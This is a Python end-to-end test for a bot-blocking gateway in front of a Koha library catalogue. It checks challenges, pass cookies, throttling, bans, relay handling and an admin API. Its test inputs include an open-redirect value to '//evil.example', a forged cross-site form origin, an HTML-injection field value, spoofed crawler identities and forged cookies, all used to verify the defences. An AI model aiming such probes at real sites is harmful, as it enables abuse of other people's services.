#!/usr/bin/env python3
"""End-to-end test: mock Koha <- gatekeeper <- simulated readers and crawlers."""
import http.client, json, os, re, socket, subprocess, sys, tempfile, time, urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
BIN = os.environ.get("SENTINEL_BIN", os.path.join(ROOT, "target", "debug", "koha-sentinel"))
WASM = os.path.join(ROOT, "gatekeeper", "assets", "pow.wasm")
work = tempfile.mkdtemp(prefix="ks-e2e-")
GATE, ADMIN, PLACK = (os.path.join(work, n) for n in ("gate.sock", "admin.sock", "plack.sock"))
BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"

class UnixConn(http.client.HTTPConnection):
    def __init__(self, path):
        super().__init__("localhost"); self.sock_path = path
    def connect(self):
        self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); self.sock.connect(self.sock_path)

def req(path, ip="203.0.113.10", ua=BROWSER, cookie=None, method="GET", body=None, headers=None, sock=None, accept="text/html"):
    c = UnixConn(sock or GATE)
    h = {"Host": "catalog.example.org", "X-Forwarded-For": ip, "X-Forwarded-Proto": "https"}
    if ua is not None: h["User-Agent"] = ua
    if ua and ua.startswith("Mozilla/5.0 ("):  # what every current browser sends
        h.update({"Sec-Fetch-Mode": "navigate", "Accept-Language": "en-US,en;q=0.8"})
    if accept: h["Accept"] = accept
    if cookie: h["Cookie"] = cookie
    h.update(headers or {})
    h = {k: v for k, v in h.items() if v is not None}
    c.putrequest(method, path, skip_accept_encoding=True, skip_host=True)
    for k, v in h.items(): c.putheader(k, v)
    if body is not None: c.putheader("Content-Length", str(len(body)))
    c.endheaders(body.encode() if body else None)
    r = c.getresponse(); data = r.read(); c.close()
    return r.status, {k.title(): v for k, v in r.getheaders()}, data.decode("utf-8", "replace")

def admin(method, path, body=None, token=None):
    h = {"Authorization": "Bearer " + (token if token is not None else TOKEN)}
    return req(path, method=method, body=json.dumps(body) if body is not None else None, headers=h, sock=ADMIN)

passed = failed = 0
def check(name, cond, detail=""):
    global passed, failed
    if cond: passed += 1; print(f"  ok    {name}")
    else: failed += 1; print(f"  FAIL  {name}  {detail}")

def solve_challenge(page, ip, ua=BROWSER, signals="0"):
    ch = re.search(r'data-challenge="([^"]+)"', page).group(1)
    bits = re.search(r'data-bits="(\d+)"', page).group(1)
    redir = re.search(r'data-redirect="([^"]+)"', page).group(1).replace("&amp;", "&")
    nonce = subprocess.check_output(["node", os.path.join(os.path.dirname(__file__), "solve.mjs"), WASM, ch, bits]).decode().strip()
    q = {"c": ch, "n": nonce, "r": redir}
    if signals is not None: q["s"] = signals
    q = urllib.parse.urlencode(q)
    return req("/koha-sentinel/verify?" + q, ip=ip, ua=ua), ch, nonce, redir

cfg = json.loads(subprocess.check_output([BIN, "default-config", "--instance", "demo"]))
cfg["server"].update(listen="unix:" + GATE, admin_listen="unix:" + ADMIN, upstream="unix:" + PLACK, mode="enforce")
cfg["events"]["allow_sample"] = 1
cfg["challenge"]["difficulty"] = 12
cfg["challenge"]["attack_difficulty"] = 14
cfg["policy"]["allow_cidrs"] = ["192.0.2.0/24"]
SHARED = os.path.join(work, "shared-geo"); os.makedirs(SHARED)
cfg["client_ip"]["shared_geo_dir"] = SHARED
cfg_path = os.path.join(work, "sentinel.json")
json.dump(cfg, open(cfg_path, "w"))

procs = [subprocess.Popen([sys.executable, os.path.join(os.path.dirname(__file__), "mock_koha.py"), PLACK]),
         subprocess.Popen([BIN, "run", "--config", cfg_path], stderr=open(os.path.join(work, "gate.log"), "w"))]
try:
    for _ in range(100):
        if all(os.path.exists(p) for p in (GATE, ADMIN, PLACK)): break
        time.sleep(0.05)
    TOKEN = open(os.path.join(work, "admin.token")).read().strip()
    SEARCH = "/cgi-bin/koha/opac-search.pl?q=dune&limit=au:Herbert"

    print("Readers")
    s, h, b = req("/cgi-bin/koha/opac-main.pl")
    check("home page is proxied untouched", s == 200 and json.loads(b)["path"] == "/opac/opac-main.pl", f"{s} {b[:80]}")
    check("Host and X-Forwarded-For reach Koha", (lambda hh: hh.get("host") == "catalog.example.org" and hh.get("x-forwarded-for") == "203.0.113.10")({k.lower(): v for k, v in json.loads(b)["headers"].items()}))
    bare = {"X-Forwarded-For": None, "X-Forwarded-Proto": None, "Host": "localhost"}
    setup_ua = "Mozilla/5.0 (koha-sentinel setup)"
    check("the setup script's own check reaches Koha", req("/cgi-bin/koha/opac-main.pl", ua=setup_ua, headers=bare)[0] == 200)
    req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.250", ua=setup_ua)
    req("/cgi-bin/koha/opac-main.pl", headers=bare)
    def logged():
        events = json.loads(admin("GET", "/api/v1/logs?from=0&to=99999999999")[2])["result"]["events"]
        return [e["ip"] for e in events if e["ip"] in ("0.0.0.0", "203.0.113.250")]
    for _ in range(60):
        if len(logged()) >= 2: break
        time.sleep(0.1)
    time.sleep(0.5)
    check("it is not logged, but a visitor using its name is", sorted(logged()) == ["0.0.0.0", "203.0.113.250"], str(logged()))
    s, h, b = req(SEARCH)
    check("first search gets the challenge page", s == 200 and "data-challenge" in b and h.get("Cache-Control") == "no-store", f"{s}")
    (s, h, _), ch, nonce, redir = solve_challenge(b, "203.0.113.10")
    cookie = h.get("Set-Cookie", "").split(";")[0]
    check("solving it sets a pass cookie and redirects back", s == 303 and h.get("Location") == SEARCH and cookie.startswith("koha_sentinel=p2."), f"{s} {h}")
    check("cookie is HttpOnly, Secure, SameSite=Lax", all(x in h.get("Set-Cookie", "") for x in ("HttpOnly", "Secure", "SameSite=Lax")))
    s, h, b = req(SEARCH, cookie=cookie)
    check("search with the pass reaches Koha", s == 200 and json.loads(b)["path"].startswith("/opac/opac-search.pl?q=dune"), f"{s} {b[:80]}")
    s, h, b = req(SEARCH, ip="203.0.113.77", cookie=cookie)
    check("pass works across the reader's /24", s == 200 and "data-challenge" not in b)
    s, h, b = req(SEARCH, ip="198.51.100.5", cookie=cookie)
    check("pass stolen to another network is useless", "data-challenge" in b)
    s, h, b = req(SEARCH, cookie=cookie, ua="Mozilla/5.0 (X11; Linux x86_64; rv:141.0) Gecko/20100101 Firefox/141.0")
    check("a pass does not carry over to another browser string", "data-challenge" in b)
    s, h, b = req(SEARCH, cookie="koha_sentinel=p1.9999999999.abc")
    check("old-style passes are no longer accepted", "data-challenge" in b)
    print("Automated browsers")
    for sig, name in ((None, "an answer sent without the page's script"), ("1", "a browser that says it is automated (webdriver)"), ("2", "headless Chrome"), ("4", "a browser string that does not match the browser")):
        s, h, b = req(SEARCH, ip="203.0.113.120")
        (s, h, _), *_ = solve_challenge(b, "203.0.113.120", signals=sig)
        check(f"{name} is refused", s == 303 and "koha_sentinel=" not in h.get("Set-Cookie", "") and "koha_sentinel_auto=1" in h.get("Set-Cookie", ""), str(h))
    ev = json.loads(admin("GET", "/api/v1/events?since=0&limit=3000")[2])["events"]
    rules = [e["rule"] for e in ev if e["ip"] == "203.0.113.120" and e["action"] == "failed"]
    check("and the reason is logged", "automation: no-page-script" in rules and "automation: webdriver" in rules and "automation: headless" in rules, str(rules))
    s, h, b = req(SEARCH, ip="203.0.113.121")
    (s, h, _), *_ = solve_challenge(b, "203.0.113.121", signals="144")
    ev = json.loads(admin("GET", "/api/v1/events?since=0&limit=3000")[2])["events"]
    check("softer signs only get noted on the solve", "Set-Cookie" in h and any(e["rule"] == "challenge: no-languages, software-graphics" for e in ev if e["ip"] == "203.0.113.121"), str([e["rule"] for e in ev if e["ip"] == "203.0.113.121"]))
    cfg["challenge"]["pass_budget"] = 25
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    s, h, b = req(SEARCH, ip="203.0.113.122")
    (s, h, _), *_ = solve_challenge(b, "203.0.113.122")
    budget_cookie = h["Set-Cookie"].split(";")[0]
    light = [("data-challenge" in req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.122", cookie=budget_cookie)[2]) for _ in range(10)]
    pages = [("data-challenge" in req(f"/cgi-bin/koha/opac-detail.pl?biblionumber={i}", ip="203.0.113.122", cookie=budget_cookie)[2]) for i in range(27)]
    check("a pass covers a set number of record and search pages, then asks again", pages[:25] == [False] * 25 and pages[25] and pages[26], str(pages))
    check("light pages do not use it up", light == [False] * 10, str(light))
    cfg["challenge"]["pass_budget"] = 300
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    q = urllib.parse.urlencode({"c": ch, "n": nonce, "r": redir})
    s, h, _ = req("/koha-sentinel/verify?" + q)
    check("a solved challenge cannot be replayed", s == 303 and "Set-Cookie" not in h)
    s, h, _ = req("/koha-sentinel/verify?" + urllib.parse.urlencode({"c": ch, "n": "1", "r": "//evil.example"}))
    check("open redirect is refused", h.get("Location") == "/")
    s, h, b = req("/cgi-bin/koha/opac-search.pl", method="POST", body="q=dune", cookie=cookie)
    check("POST bodies are forwarded", s == 200 and json.loads(b)["body"] == "q=dune")
    s, h, b = req("/cgi-bin/koha/redirect", cookie=cookie)
    check("internal redirects are rewritten to public paths", s == 302 and h.get("Location") == "/cgi-bin/koha/opac-user.pl", str(h))
    s, h, b = req(SEARCH, ip="192.0.2.50", ua="curl/8.0")
    check("staff network on the allow list skips every check", s == 200 and "data-challenge" not in b)
    s, h, b = req("/api/v1/app.pl/api/v1/public/libraries", accept="application/json")
    check("OPAC API calls are never challenged", s == 200 and json.loads(b)["path"] == "/api/v1/app.pl/api/v1/public/libraries")
    for name, ctype in (("challenge.js", "text/javascript"), ("worker.js", "text/javascript"), ("challenge.css", "text/css"), ("pow.wasm", "application/wasm")):
        s, h, b = req("/koha-sentinel/" + name)
        check(f"asset {name}", s == 200 and h["Content-Type"].startswith(ctype) and "immutable" in h["Cache-Control"])

    print("Odd spellings of a page's address")
    ODD = ["opac-search.pl/x?q=perl", "opac-search.pl/?q=perl", "opac-search.pl%2Fx?q=perl", "opac-search.pl%5Cx?q=perl", "opac-search%2Epl?q=perl", "./opac-search.pl?q=perl", "/opac-search.pl?q=perl",
           "opac-detail.pl/x?biblionumber=5", "opac-MARCdetail.pl/x?biblionumber=5", "opac-export.pl/x?bib=5", "unapi/x?id=koha:biblionumber:1"]
    for n, odd in enumerate(ODD):
        s, h, b = req("/cgi-bin/koha/" + odd, ip=f"198.51.101.{n + 1}")
        check(f"{odd} gets the check", "data-challenge" in b, f"{s} {b[:80]}")
    pages = [req(f"/cgi-bin/koha/opac-detail.pl/x?biblionumber={i}", ip="198.51.101.50") for i in range(60)]
    check("60 such record requests from one address: none reach Koha", not any('"path"' in b for _, _, b in pages))
    s, h, b = req("/cgi-bin/koha/opac-search.pl/x?q=perl", cookie=cookie)
    check("a reader with a pass still gets the address as sent", s == 200 and json.loads(b)["path"] == "/opac/opac-search.pl/x?q=perl", f"{s} {b[:80]}")
    ev = json.loads(admin("GET", "/api/v1/events?since=0&limit=3000")[2])["events"]
    check("and the logs show it as sent", any(e["path"] == "/cgi-bin/koha/opac-detail.pl/x" and e["rule"] in ("catalog-check", "catalog") for e in ev))
    admin("POST", "/api/v1/attack", {"on": False})
    s, _, b = req("/api/v1/app.pl/api/v1/public/libraries", ip="198.51.101.60", accept="application/json")
    check("API calls, which carry a path after app.pl, are untouched", s == 200 and "public/libraries" in b, f"{s}")

    print("Forms sent without a valid pass")
    FORM = {"Content-Type": "application/x-www-form-urlencoded", "Sec-Fetch-Site": "same-origin"}
    SUGGEST = "/cgi-bin/koha/opac-suggestions.pl"
    s, h, b = req(SUGGEST, ip="203.0.113.130", method="POST", body="title=Caf%C3%A9+%22x%22%3Cb%3E&note=a%0D%0Ab&title=2&t={{UA}}", headers=FORM)
    check("a reader's form gets the check page, not raw JSON", s == 200 and "data-challenge" in b and "challenge_required" not in b, f"{s} {b[:80]}")
    check("which carries the fields, escaped", 'action="/cgi-bin/koha/opac-suggestions.pl"' in b and 'name="title" value="Café &quot;x&quot;&lt;b&gt;"' in b and 'name="title" value="2"' in b and 'value="{{UA}}"' in b, b[-900:])
    s, h, b = req(SUGGEST, ip="203.0.113.130", method="POST", body="title=x", headers={**FORM, "Sec-Fetch-Site": "cross-site"})
    check("a form posted from another site is never sent on by itself", "data-challenge" in b and "<form" not in b and "ks-form-again" in b, b[-500:])
    s, h, b = req(SUGGEST, ip="203.0.113.130", method="POST", body="title=x", headers={**FORM, "Sec-Fetch-Site": None, "Origin": "https://evil.example"})
    check("nor when only Origin tells", "<form" not in b and "ks-form-again" in b)
    s, h, b = req(SUGGEST, ip="203.0.113.130", method="POST", body="title=" + "x" * 3000000, headers=FORM)
    check("a very long form asks to be sent again", "data-challenge" in b and "ks-form-again" in b, f"{s}")
    s, h, b = req(SUGGEST, ip="203.0.113.130", method="POST", body="title=x", headers={**FORM, "Sec-Fetch-Mode": "cors"}, accept="*/*")
    check("a script's POST still gets JSON", s == 403 and "challenge_required" in b, f"{s}")

    print("Crawlers")
    s, h, b = req(SEARCH, ip="198.51.100.20", ua="Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)")
    check("announced AI crawler is denied", s == 403 and "Access denied" in b, f"{s}")
    s, h, b = req("/cgi-bin/koha/opac-detail.pl?biblionumber=5", ip="198.51.100.21", ua="Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)")
    check("fake Googlebot (fails DNS check) is challenged", "data-challenge" in b, f"{s}")
    s, h, b = req("/cgi-bin/koha/opac-main.pl", ip="198.51.100.22", ua=None, accept=None)
    check("no User-Agent is challenged even on light pages", "data-challenge" in b, f"{s}")
    s, h, b = req(SEARCH + "&limit=a&limit=b&limit=c", ip="198.51.100.23", ua="python-requests/2.32")
    check("script stacking facets is challenged by weight", "data-challenge" in b, f"{s}")
    s, h, b = req(SEARCH + "&limit=a&limit=b&limit=c&offset=5000", ip="198.51.100.24", ua=None)
    check("no UA + facet explosion + deep paging is denied by weight", s == 403, f"{s}")
    s, h, b = req(SEARCH, ip="198.51.100.25", accept="application/json")
    check("non-browser fetch gets JSON 403, not a page", s == 403 and "challenge_required" in b)
    statuses = [req("/cgi-bin/koha/opac-main.pl", ip="198.51.100.30")[0] for _ in range(170)]
    check("flooding light pages hits the overall limit (429)", statuses[:150] == [200] * 150 and 429 in statuses, str(statuses[145:160]))
    # A bot that solved the challenge once still cannot hammer search.
    s, h, b = req(SEARCH, ip="198.51.100.40")
    (s, h, _), *_ = solve_challenge(b, "198.51.100.40")
    bot_cookie = h["Set-Cookie"].split(";")[0]
    statuses = [req(SEARCH, ip="198.51.100.40", cookie=bot_cookie)[0] for _ in range(40)]
    check("bot holding a pass is throttled on search (429 after about 30)", 30 <= statuses.count(200) <= 36 and statuses[-1] == 429, json.dumps([(e["action"], e["rule"]) for e in json.loads(admin("GET", "/api/v1/events?since=0&limit=2000")[2])["events"] if e["ip"] == "198.51.100.40"][:6]))
    s, h, b = req(SEARCH, ip="2001:db8:77::1")
    (s, h, _), *_ = solve_challenge(b, "2001:db8:77::1")
    v6_cookie = h["Set-Cookie"].split(";")[0]
    statuses = [req(SEARCH, ip=f"2001:db8:77::{i + 2:x}", cookie=v6_cookie)[0] for i in range(40)]
    check("an IPv6 bot rotating through its /64 shares one search limit", 30 <= statuses.count(200) <= 36 and statuses[-1] == 429, str(statuses))

    print("Admin API")
    check("no token is refused", admin("GET", "/api/v1/status", token="nope")[0] == 401)
    s, _, b = admin("GET", "/api/v1/status"); st = json.loads(b)
    check("status", s == 200 and st["instance"] == "demo" and st["mode"] == "enforce" and len(st["rules"]) == 19, b[:200])
    s, _, b = admin("GET", "/api/v1/stats"); stats = json.loads(b); t = stats["totals"]
    check("counters add up", t["deny"] >= 2 and t["challenge"] >= 6 and t["solved"] == 5 and t["throttle"] >= 10 and t["failed_challenges"] == 6, json.dumps(t))
    check("top offenders are ranked", stats["top_ips"][0]["ip"] in ("198.51.100.30", "198.51.100.40"), json.dumps(stats["top_ips"][:2]))
    s, _, b = admin("GET", "/api/v1/events?since=0&limit=500"); ev = json.loads(b)
    actions = {e["action"] for e in ev["events"]}
    check("event feed carries every kind of decision", {"challenge", "deny", "throttle", "solved", "failed"} <= actions, str(actions))
    s, _, b2 = admin("GET", f"/api/v1/events?since={ev['last_seq']}")
    check("cursor returns only new events", json.loads(b2)["events"] == [])
    s, _, b = admin("POST", "/api/v1/bans", {"target": "203.0.113.200", "ttl_secs": 3600, "reason": "test"})
    check("ban is accepted", s == 200)
    check("banned address is denied at once", req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.200")[0] == 403)
    admin("DELETE", "/api/v1/bans?target=203.0.113.200")
    s, _, b = admin("POST", "/api/v1/bans", {"target": "2001:db8:88::5", "ttl_secs": 3600})
    check("blocking an IPv6 address blocks its /64", s == 200 and json.loads(b)["ban"]["net"] == "2001:db8:88::/64" and req("/cgi-bin/koha/opac-main.pl", ip="2001:db8:88::abcd")[0] == 403, b[:200])
    admin("DELETE", "/api/v1/bans?target=2001:db8:88::/64")
    check("and unblocking the /64 lets it back in", req("/cgi-bin/koha/opac-main.pl", ip="2001:db8:88::abcd")[0] == 200)
    check("unban restores access", req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.200")[0] == 200)
    s, _, b = admin("POST", "/api/v1/bans", {"target": "127.0.0.1"})
    check("a trusted proxy cannot be blocked", s == 400 and "trusted proxy" in b, f"{s} {b[:120]}")
    s, _, b = admin("GET", "/api/v1/stats"); st = json.loads(b)
    seen = sum(st["totals"][k] for k in ("allow", "pass", "challenge", "deny", "throttle"))
    for _ in range(2 * seen + 150):   # outweigh everything sent so far
        req("/cgi-bin/koha/opac-main.pl", ip="10.0.0.5")
    s, _, b = admin("GET", "/api/v1/stats"); st = json.loads(b)
    check("a private address carrying most traffic is flagged as a proxy", (st.get("proxy_suspect") or {}).get("ip") == "10.0.0.5", json.dumps(st.get("proxy_suspect")))
    s, _, b = admin("POST", "/api/v1/bans", {"target": "10.0.0.0/24"})
    check("the address most visitors arrive through cannot be blocked", s == 400 and "Trusted proxies" in b, f"{s} {b[:120]}")
    s, _, b = admin("GET", "/api/v1/stats"); st = json.loads(b)
    seen = sum(st["totals"][k] for k in ("allow", "pass", "challenge", "deny", "throttle"))
    # Before it is trusted, a relay carries everyone under one address:
    # nothing is enforced against it, so no limit or block can lock everyone out.
    codes = set()
    for i in range(30):
        s, _, b = req(f"/cgi-bin/koha/opac-search.pl?q=pending{i}", ip=f"198.51.100.{i + 1}, 10.0.0.9", ua="python-requests/2.32")
        codes.add(s if "data-challenge" not in b else "check")
    for i in range(6):
        req(f"/cgi-bin/koha/nothing-here-{i}.pl", ip="198.51.100.9, 10.0.0.9")
    check("an untrusted relay is never refused, slowed or checked", codes == {200}, str(codes))
    s, _, b = admin("GET", "/api/v1/bans")
    check("and missing pages through it block nobody", not any("10.0.0.9" in x["target"] for x in json.loads(b)["bans"]), b[:200])
    s, _, b = admin("POST", "/api/v1/bans", {"target": "10.0.0.9"})
    check("a relay cannot be blocked by hand, even before it is trusted", s == 400 and "relay" in b, f"{s} {b[:160]}")
    for i in range(2 * seen + 150):   # a relay that passes real visitors on
        req("/cgi-bin/koha/opac-main.pl", ip=f"198.51.100.{i % 200 + 1}, 10.0.0.9")
    time.sleep(6)
    s, _, b = admin("GET", "/api/v1/status")
    check("a relay forwarding real addresses is trusted by itself", "10.0.0.9" in json.loads(b).get("auto_trusted", []), b[:200])
    req("/cgi-bin/koha/opac-search.pl?q=relay", ip="198.51.100.250, 10.0.0.9")
    s, _, b = admin("GET", "/api/v1/events?since=0&limit=3")
    check("visitors behind it show their real address", any(e["ip"] == "198.51.100.250" for e in json.loads(b)["events"]), b[-300:])
    s, _, b = admin("POST", "/api/v1/bans", {"target": "10.0.0.9"})
    check("a relay trusted by itself cannot be blocked", s == 400 and "trusted proxy" in b, f"{s} {b[:120]}")
    live = json.loads(admin("GET", "/api/v1/config")[2]); live["policy"]["deny_cidrs"] = ["10.0.0.9/32"]
    s, _, b = admin("PUT", "/api/v1/config", live)
    check("Always blocked can't cover the relay", s == 400 and "covers the relay" in b, f"{s} {b[:160]}")
    live = json.loads(admin("GET", "/api/v1/config")[2]); live["policy"]["apps"] = [{"name": "Monitor", "cidrs": ["10.0.0.0/24"]}]
    s, _, b = admin("PUT", "/api/v1/config", live)
    check("a trusted application can't cover the relay", s == 400 and "covers the relay" in b and "Monitor" in b, f"{s} {b[:160]}")
    live["policy"]["apps"] = [{"name": "UptimeRobot", "cidrs": ["198.51.100.201/32"], "preset": "uptimerobot", "updated": "2026-12-21"}]
    s, _, b = admin("PUT", "/api/v1/config", live)
    check("a trusted application saves", s == 200, f"{s} {b[:160]}")
    codes = [req("/cgi-bin/koha/opac-search.pl?q=x", ip="198.51.100.201", ua=None, accept=None)[0] for _ in range(40)]
    check("it skips checks and limits", all(c == 200 for c in codes), str(codes))
    for i in range(5):
        req(f"/cgi-bin/koha/nothere-{i}.pl", ip="198.51.100.201", ua=None)
    s, _, b = admin("GET", "/api/v1/events?since=0&limit=2000")
    check("and the Live feed names it", any(e["ip"] == "198.51.100.201" and e["rule"] == "app: UptimeRobot" for e in json.loads(b)["events"]), b[-300:])
    check("its missing pages block nothing", not any(x["net"].startswith("198.51.100.201") for x in json.loads(admin("GET", "/api/v1/bans")[2])["bans"]))
    live["policy"]["apps"] = []
    admin("PUT", "/api/v1/config", live)
    s, _, b = admin("POST", "/api/v1/relays/recheck")
    r = json.loads(b) if s == 200 else {}
    check("checking for the relay again forgets and finds it anew", r.get("forgot") == ["10.0.0.9"] and r.get("found") == "10.0.0.9" and r.get("auto_trusted") == ["10.0.0.9"], b[:300])
    check("and lists the private addresses it has seen", any(c["ip"] == "10.0.0.9" and c["forwarded"] > 0 for c in r.get("candidates", [])), b[:300])
    s, _, b = admin("GET", "/api/v1/status")
    check("the relay that hides addresses is not trusted by itself", "10.0.0.5" not in json.loads(b).get("auto_trusted", []))
    s, _, b = admin("GET", "/api/v1/events?since=0&limit=5")
    check("events carry the forwarded chain", all("forwarded" in e for e in json.loads(b)["events"]), b[:200])
    s, _, b = admin("GET", "/api/v1/stats"); before = json.loads(b)["totals"]
    req("/cgi-bin/koha/opac-detail.pl?biblionumber=999999", ip="192.0.2.44")
    req("/cgi-bin/koha/errors/404.pl", ip="192.0.2.44")
    s, _, b = admin("GET", "/api/v1/stats"); after = json.loads(b)["totals"]
    check("not-found pages are kept out of the allowed count", after["not_found"] - before["not_found"] == 2 and after["allow"] == before["allow"], f"{before} {after}")
    s, _, b = admin("GET", "/api/v1/events?since=0&limit=2000")
    check("and show as not found in the feed", sum(1 for e in json.loads(b)["events"] if e["ip"] == "192.0.2.44" and e["action"] == "notfound") == 2)
    s, _, b = admin("GET", "/api/v1/logs?from=0&to=99999999999&action=notfound")
    r = json.loads(b)["result"]
    check("the Not found search lists the missing paths", r["total"] >= 2 and any(x["key"] == "/cgi-bin/koha/errors/404.pl" for x in r["top_paths"]), b[:300])
    s, _, b = admin("GET", "/api/v1/logs?from=0&to=99999999999&action=%21notfound&ip=192.0.2.44")
    check("and the All view leaves them out", json.loads(b)["result"]["total"] == 0, b[:200])
    def banned(net):
        return any(x["net"] == net for x in json.loads(admin("GET", "/api/v1/bans")[2])["bans"])
    req("/cgi-bin/koha/nothere.pl", ip="192.0.2.44")
    admin("POST", "/api/v1/attack", {"on": False})  # earlier tests set off a spike
    check("the allow list is never blocked for missing pages", not banned("192.0.2.44/32"))
    for i in range(2):
        s, _, b = req(f"/cgi-bin/koha/nothere-{i}.pl", ip="203.0.113.60")
    check("two missing pages do not block", s == 404 and not banned("203.0.113.60/32"), f"{s}")
    req("/cgi-bin/koha/errors/404.pl", ip="203.0.113.60")
    check("the third missing page blocks the address", banned("203.0.113.60/32"))
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.60")
    check("and it is refused afterwards", s == 403, f"{s}")
    ban = [x for x in json.loads(admin("GET", "/api/v1/bans")[2])["bans"] if x["net"] == "203.0.113.60/32"][0]
    check("for 24 hours, with the reason", 86300 < ban["expires"] - time.time() <= 86400 and "missing pages" in ban["reason"], json.dumps(ban))
    admin("DELETE", "/api/v1/bans?target=203.0.113.60")
    for i in range(5):
        req(f"/opac-tmpl/bootstrap/images/nothere-{i}.png", ip="203.0.113.61")
        req(f"/api/v1/public/nothere/{i}", ip="203.0.113.61")
    check("missing images and API calls are not counted", not banned("203.0.113.61/32"))
    for i in range(3):
        req(f"/cgi-bin/koha/nothere-{i}.pl", ip=f"2001:db8:77::{i + 1}")
    check("IPv6 addresses in one /64 count together and block the /64", banned("2001:db8:77::/64"))
    admin("DELETE", "/api/v1/bans?target=2001:db8:77::/64")
    s, h, b = req("/cgi-bin/koha/opac-detail.pl?biblionumber=1", ip="203.0.113.67")
    (s, h, _), *_ = solve_challenge(b, "203.0.113.67")
    reader = h["Set-Cookie"].split(";")[0]
    for i in range(8):
        s, _, b = req(f"/cgi-bin/koha/opac-detail.pl?biblionumber=999999&n={i}", ip="203.0.113.67", cookie=reader)
    check("a reader who passed the check is never blocked for deleted records", s == 404 and not banned("203.0.113.67/32"), f"{s}")
    for i in range(3):
        req(f"/cgi-bin/koha/nothere-{i}.pl", ip="203.0.113.67", cookie="koha_sentinel=p2.9999999999.x.y")
    check("a made-up pass does not help", banned("203.0.113.67/32"))
    admin("DELETE", "/api/v1/bans?target=203.0.113.67")
    # Apache shows Koha's errors/404.pl for every missing file, so one page
    # with a missing icon arrives as a burst of error-page hits.
    for dest in ["document", "image", "image", "image", "script"]:
        req("/cgi-bin/koha/errors/404.pl", ip="203.0.113.64", headers={"Sec-Fetch-Dest": dest})
    for _ in range(3):
        req("/cgi-bin/koha/errors/404.pl", ip="203.0.113.64", accept="image/avif,image/webp,*/*")
    check("a page whose icons are missing is not a scanner", not banned("203.0.113.64/32"))
    s, h, b = req("/cgi-bin/koha/errors/404.pl", ip="203.0.113.64", headers={"Sec-Fetch-Dest": "image"})
    check("a missing image gets a small 404 from Sentinel, not Koha's page", s == 404 and '"path"' not in b and "Not found" in b, f"{s} {b[:80]}")
    s, h, b = req("/cgi-bin/koha/errors/404.pl", ip="203.0.113.66", headers={"Sec-Fetch-Dest": "document"})
    check("a missing page still gets Koha's own page", '"path"' in b, f"{s} {b[:80]}")
    for _ in range(4):
        req("/cgi-bin/koha/errors/404.pl", ip="203.0.113.65", headers={"Sec-Fetch-Dest": "document"})
    check("a burst of error pages counts as one missing page", not banned("203.0.113.65/32"))
    req("/cgi-bin/koha/nothere-a.pl", ip="203.0.113.65"); req("/cgi-bin/koha/nothere-b.pl", ip="203.0.113.65")
    check("and real missing pages still add up to a block", banned("203.0.113.65/32"))
    admin("DELETE", "/api/v1/bans?target=203.0.113.65")
    cfg["policy"]["not_found_block"] = {"enabled": True, "after": 0, "window_secs": 600, "block_secs": 86400}
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("a zero count is refused", s == 400 and "missing pages" in b, f"{s} {b[:160]}")
    cfg["policy"]["not_found_block"].update(enabled=False, after=3)
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    for i in range(4):
        req(f"/cgi-bin/koha/nothere-{i}.pl", ip="203.0.113.62")
    check("switched off, missing pages block nobody", s == 200 and not banned("203.0.113.62/32"), f"{s}")
    cfg["policy"]["not_found_block"]["enabled"] = True
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    cfg["policy"]["block_countries"] = ["KP"]; cfg["policy"]["check_countries"] = ["BR"]
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("country lists are accepted", s == 200, b[:120])
    edge = {"CF-IPCountry": "KP", "CF-Connecting-IP": "203.0.113.77"}
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=edge)
    check("a blocked country is refused (through Cloudflare)", s == 403, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.78", headers={"CF-IPCountry": "KP"})
    check("a country header sent without Cloudflare is ignored", s == 200, f"{s}")
    s, _, b = req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers={"CF-IPCountry": "BR", "CF-Connecting-IP": "203.0.113.79"})
    check("an always-checked country gets the check on every page", s == 200 and "data-challenge" in b, f"{s}")
    s, _, b = req("/api/v1/public/libraries", ip="173.245.48.10", headers={"CF-IPCountry": "BR", "CF-Connecting-IP": "203.0.113.79"}, accept="application/json")
    check("but the catalog's own API calls are not checked", "data-challenge" not in b, f"{s}")
    cfg["policy"]["block_countries"] = ["Korea"]
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("a country name instead of a code is refused in words", s != 200 and "country code" in b, b[:120])
    print("Local country database")
    os.makedirs(os.path.join(work, "geo"), exist_ok=True)
    subprocess.check_call([sys.executable, os.path.join(os.path.dirname(__file__), "mkgeo.py"), os.path.join(work, "geo", "incoming.csv.gz")])
    for _ in range(40):
        st = json.loads(admin("GET", "/api/v1/status")[2])
        if st["country"]["db_ranges"]: break
        time.sleep(1)
    check("a downloaded country file is turned into a table by itself", st["country"]["db_ranges"] > 0 and not os.path.exists(os.path.join(work, "geo", "incoming.csv.gz")) and os.path.exists(os.path.join(work, "geo", "country.bin")), json.dumps(st["country"]))
    check("Cloudflare traffic is noticed", st["country"]["cloudflare_seen"] > 0, json.dumps(st["country"]))
    req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.90")
    ev = json.loads(admin("GET", "/api/v1/events?since=0&limit=3000")[2])["events"]
    check("with the database off, visitors outside Cloudflare have no country", all(not e.get("country") for e in ev if e["ip"] == "203.0.113.90"))
    cfg["client_ip"]["country_db"] = True; cfg["policy"]["block_countries"] = ["BR"]; cfg["policy"]["check_countries"] = []
